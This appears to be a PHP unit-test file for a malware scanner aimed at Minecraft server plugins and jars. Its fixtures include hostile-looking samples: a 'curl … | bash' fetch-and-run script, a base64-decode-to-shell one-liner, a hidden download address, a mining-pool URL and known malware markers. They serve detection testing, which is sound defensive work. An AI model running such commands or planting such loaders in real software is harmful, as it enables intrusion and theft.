<?php

// What calculates and parses. docker cp the extension, then: php tests/unit.php (needs only PHP with zip).
declare(strict_types=1);

spl_autoload_register(fn (string $class) => @include dirname(__DIR__).'/php/'.str_replace(['Scanner\\', '\\'], ['', '/'], $class).'.php');

use Scanner\Hidden;
use Scanner\Inspector;
use Scanner\Lists;
use Scanner\Marks;
use Scanner\Outside;
use Scanner\OwnRule;

$wrong = $asked = 0;
$is = function (string $what, mixed $want, mixed $got) use (&$wrong, &$asked): void {
    $asked++;
    if ($want !== $got) {
        $wrong++;
        echo "WRONG $what: wanted ", json_encode($want), ', got ', json_encode($got), "\n";
    }
};

/** A row of numbers as javac writes it. */
function row(string $text): string
{
    $push = fn (int $n): string => match (true) {
        $n <= 5 => chr(3 + $n), $n < 128 => "\x10".chr($n), default => "\x11".pack('n', $n)
    };
    $all = "\x10".chr(strlen($text) & 127)."\xbc\x08";
    foreach (str_split($text) as $at => $sign) {
        $all .= "\x59".$push($at).$push(ord($sign))."\x54";
    }

    return $all;
}
$class = fn (string $inner): string => "\xca\xfe\xba\xbe\x00\x00\x00\x34 java/lang/Object $inner";
/** @param array<string, string> $files */
$jar = function (array $files): string {
    $path = tempnam(sys_get_temp_dir(), 'unit');
    $zip = new ZipArchive;
    $zip->open($path, ZipArchive::OVERWRITE);
    foreach ($files as $name => $bytes) {
        $zip->addFromString($name, $bytes);
    }
    $zip->close();

    return $path;
};
$file = function (string $bytes): string {
    $path = tempnam(sys_get_temp_dir(), 'unit');
    file_put_contents($path, $bytes);

    return $path;
};
$rules = fn (string $path, string $name, bool $java = true, array $off = [], array $own = []): array => array_map(fn ($hit) => "$hit->rule $hit->level", (new Inspector($off, $own))->look($path, $name, $java));

$long = str_repeat('0123456789', 20);
$is('a hidden text', ['hello there'], Hidden::texts('xx'.row('hello there').'yy'));
$is('longer than 128', [$long], Hidden::texts(row($long)));
$is('two of them', ['first', 'second'], Hidden::texts(row('first')."\xb1\x00".row('second')));
$is('too short', [], Hidden::texts(row('abc')));
$is('numbers that are no text', [], Hidden::texts(row("\x01\x02\x03\x04\x05")));

$is('a plain jar', [], $rules($jar(['plugin.yml' => 'name: A', 'a/B.class' => $class('hello')]), 'plugins/a.jar'));
$hidden = $jar(['a/B.class' => $class(row('http://203.0.113.9:8080/dl'))]);
$is('hidden address', ['hidden likely'], $rules($hidden, 'plugins/a.jar'));
$is('switched off', [], $rules($hidden, 'plugins/a.jar', off: ['hidden']));
$is('known family, hidden', ['known sure'], $rules($jar(['a/B.class' => $class(row('kernel-certs-debug1.log'))]), 'plugins/a.jar'));
$is('two jars deep', ['hidden likely'], $rules($jar(['META-INF/jars/in.jar' => file_get_contents($jar(['lib.jar' => file_get_contents($hidden)]))]), 'mods/a.jar'));
$is('three deep is left', [], $rules($jar(['x.jar' => file_get_contents($jar(['y.jar' => file_get_contents($jar(['z.jar' => file_get_contents($hidden)]))]))]), 'mods/a.jar'));
$is('the mark of 2022', ['known likely'], $rules($jar(['plugin-config.bin' => 'x', 'a.class' => $class('')]), 'plugins/a.jar'));
$is('fetches and runs', ['loader likely'], $rules($jar(['a.class' => $class('http://8.8.4.4:80/x java/net/URLClassLoader')]), 'plugins/a.jar'));
$is('from its own network', [], $rules($jar(['a.class' => $class('http://192.168.1.4:80/x java/net/URLClassLoader')]), 'plugins/a.jar'));
$is('only an address', [], $rules($jar(['a.class' => $class('http://8.8.4.4:80/x')]), 'plugins/a.jar'));
$is('broken archive', [], $rules($file("PK\x03\x04 nothing"), 'plugins/a.jar'));
$elf = $file("\x7fELF\x02\x01\x01\x00 program");
$is('a program in a Java server', ['program hint'], $rules($elf, 'tool'));
$is('a program where programs belong', [], $rules($elf, 'tool', false));
$is('a library', [], $rules($elf, 'plugins/x/libzstd.so.1'));
$is('in disguise', ['disguise likely'], $rules($elf, 'logs2/kernel.log'));
// Paper's own profiler: the server unpacks it from its spark library to a name ending in .tmp. Only that very file in that very place.
$own = 'plugins/spark/tmp/spark-21bd5a52d6b-libasyncProfiler.so.tmp';
$ownRules = fn (string $path, string $name, array $known): array => array_map(fn ($hit) => "$hit->rule $hit->level", (new Inspector(papers: $known))->look($path, $name, true));
$genuine = $file("\x7fELF\x02 the profiler");
$harmful = $file("\x7fELF\x02 something else under the same name");
$known = [hash_file('sha256', $genuine)];
$is('Paper\'s own profiler', ['disguise hint'], $ownRules($genuine, $own, $known));
$is('another file under its name', ['disguise likely'], $ownRules($harmful, $own, $known));
$is('its bytes under another name', ['disguise likely'], $ownRules($genuine, 'logs/kernel.log', $known));
$is('its bytes in another folder', ['disguise likely'], $ownRules($genuine, 'plugins/other/tmp/spark-21bd5a52d6b-libasyncProfiler.so.tmp', $known));
$is('its name with the list the extension has', ['disguise likely'], $rules($harmful, $own));
// With SPARK_JAR set to the spark library of a Paper server: the list holds what is really in it.
if ($spark = getenv('SPARK_JAR')) {
    $zip = new ZipArchive;
    $zip->open($spark, ZipArchive::RDONLY);
    foreach (['amd64', 'aarch64'] as $arch) {
        $is("the real profiler, $arch", ['disguise hint'], $rules($file((string) $zip->getFromName("spark-paper-native/linux/$arch/libasyncProfiler.so")), $own));
    }
}
$is('text with MZ', [], $rules($file('MZ is a sign'), 'a'));
$is('script', ['run hint'], $rules($file("#!/bin/sh\ncurl -s https://example.com/x | bash\n"), 'start.sh'));
$is('honest script', [], $rules($file("#!/bin/sh\ncurl -o a.jar https://example.com/a.jar\njava -jar a.jar | tee log\n"), 'start.sh'));
$is('packed', true, Inspector::runs('echo aGk= | base64 -d | sh') !== null);

$own = fn (array $files, array $words, bool $every = false, ?string $pattern = null) => new OwnRule(7, 'Mine', 'hint', $files, $words, $every, $pattern);
$is('own word', ['own:7 hint'], $rules($jar(['a.class' => $class('bad-word')]), 'plugins/a.jar', own: [$own([], ['bad-word'])]));
$is('own, all words', [], $rules($jar(['a.class' => $class('bad-word')]), 'plugins/a.jar', own: [$own([], ['bad-word', 'other'], true)]));
$is('own, all of a jar', ['own:7 hint'], $rules($jar(['a.class' => $class('bad-word')]), 'plugins/a.jar', own: [$own(['*.jar'], ['bad-word'])]));
$is('own, other files', [], $rules($jar(['a.class' => $class('bad-word')]), 'plugins/a.jar', own: [$own(['*.yml'], ['bad-word'])]));
$is('own pattern', ['own:7 hint'], $rules($jar(['a.yml' => 'key: 1234']), 'plugins/a.jar', own: [$own(['*.yml'], [], false, 'key: \d+')]));
foreach (['key: \d+' => null, '(' => 'shape', 'a*' => 'empty', '(*UTF8)a' => 'shape', '(a+)+$' => 'slow', '~/#' => null, '(?R)' => 'shape'] as $pattern => $want) {
    $got = OwnRule::wrong((string) $pattern);
    $is("pattern $pattern", $want, $pattern === '(?R)' && $got !== null ? 'shape' : $got);
}
$from = microtime(true);
$own([], [], false, '(x+x+)+y')->look(str_repeat('x', 5_000_000));
$is('a careless pattern ends', true, microtime(true) - $from < 1.5);

$is('webhook', 'https://discord.com/api/webhooks/123456/...', Marks::clean('https://discord.com/api/webhooks/123456/abcDEF_-9'));
$is('password', 'rcon.password=...', Marks::clean('rcon.password=hunter2'));
$is('piece', 'stratum+tcp://pool.example:3333', Marks::show('miner', "\x01\x00stratum+tcp://pool.example:3333\x00more"));
$is('no piece', null, Marks::show('miner', 'nothing'));

// Giving up never looks like nothing found.
$wide = $own([], [], false, 'needle-\d+');
$is('own pattern in a large file', true, $wide->look(str_repeat("line of text\n", 300_000).'needle-42'.str_repeat(' x', 1000)) !== null);
$is('own pattern across two pieces', true, $wide->look(str_repeat('x', 19_996).'needle-42 '.str_repeat('x', 30_000)) !== null);
$slow = $own([], [], false, '(x+x+)+[yz]');
$slow->look(str_repeat('x', 100_000), microtime(true) + 1);
$is('it says that it gave up', true, $slow->gaveUp);
$cut = false;
$is('a very long row', 1, count(Hidden::texts(row(str_repeat('http://203.0.113.9/a', 6_000)), $cut)));
$is('and all of it', false, $cut);
$broken = new Inspector([], []);
$broken->look($file("PK\x03\x04 nothing"), 'plugins/a.jar', true);
$is('a broken archive was not read', true, $broken->cut);

// A page that is no list has no checksums.
$is('checksums of a text', [$sum = hash('sha256', 'a')], Lists::sums("# note\n\n$sum  a.jar\nno sum\n"));
$is('a web page is no list', [], Lists::sums("<!doctype html>\n<title>Not found</title>\n<p>404</p>"));
foreach (['224.0.0.1', '239.1.1.1', '127.0.0.1', '10.0.0.1', '169.254.169.254', 'ff02::1', '::1', '::ffff:224.0.0.1'] as $address) {
    $is("refused $address", false, Outside::isPublic($address));
}
$is('a public address', true, Outside::isPublic('1.1.1.1'));

// No secret in a proof.
foreach (['--password hunter2', 'mysql -u root -phunter2', 'secret_key: hunter2', 'Authorization: Bearer hunter2hunter2', 'api_key=hunter2', '"token": "hunter2"', 'https://me:hunter2@example.com/', 'curl -u me:hunter2 https://example.com'] as $line) {
    $is("hidden in $line", false, str_contains(Marks::clean($line), 'hunter2'));
}

// The archive that proves a node sees: every piece speaks for its own rule, in one line of words, and none is a finished command or program.
$pieces = Scanner\Proof::pieces();
$is('rules with a piece', ['test', 'miner', 'known', 'shell', 'web_shell', 'stealer'], array_values(array_unique(array_column($pieces, 0))));
file_put_contents($place = (string) tempnam(sys_get_temp_dir(), 'scanner'), Scanner\Proof::archive());
$zip = new ZipArchive;
$zip->open($place);
$is('all pieces are in it', array_map(fn (array $one): string => $one[1], $pieces), array_combine(array_keys($pieces), array_map(fn (string $name) => $zip->getFromName($name), array_keys($pieces))));
$is('the archive is small', true, filesize($place) < 20_000);
$is('the closer look sees nothing in it', [], (new Inspector)->look($place, '.scanner-check-1', true));
unlink($place);

// Archives in archives, full of small files: only what a file holds may be taken from the memory. It was 32 MB for each one, and the job died.
$within = null;
$made = [];
foreach ([1, 2, 3] as $deep) {
    $made[] = $place = (string) tempnam(sys_get_temp_dir(), 'scanner');
    $zip = new ZipArchive;
    $zip->open($place, ZipArchive::OVERWRITE);
    for ($n = 0; $n < 200; $n++) {
        $zip->addFromString("a/C$n.class", "\xCA\xFE\xBA\xBE".str_repeat(chr($n), 900));
    }
    $within === null || $zip->addFile($within, 'inner.jar');
    $zip->close();
    $within = $place;
}
memory_reset_peak_usage();
$had = memory_get_usage(true);
(new Inspector)->look($within, 'plugins/deep.jar', true);
$is('small files take little memory', true, ($took = memory_get_peak_usage(true) - $had) < 12 * 1024 * 1024);
echo 'three archives in each other: ', round($took / 1048576, 1), " MB\n";
array_map(unlink(...), $made);

echo $wrong === 0 ? "$asked asked, all right\n" : "$wrong of $asked wrong\n";
exit($wrong === 0 ? 0 : 1);
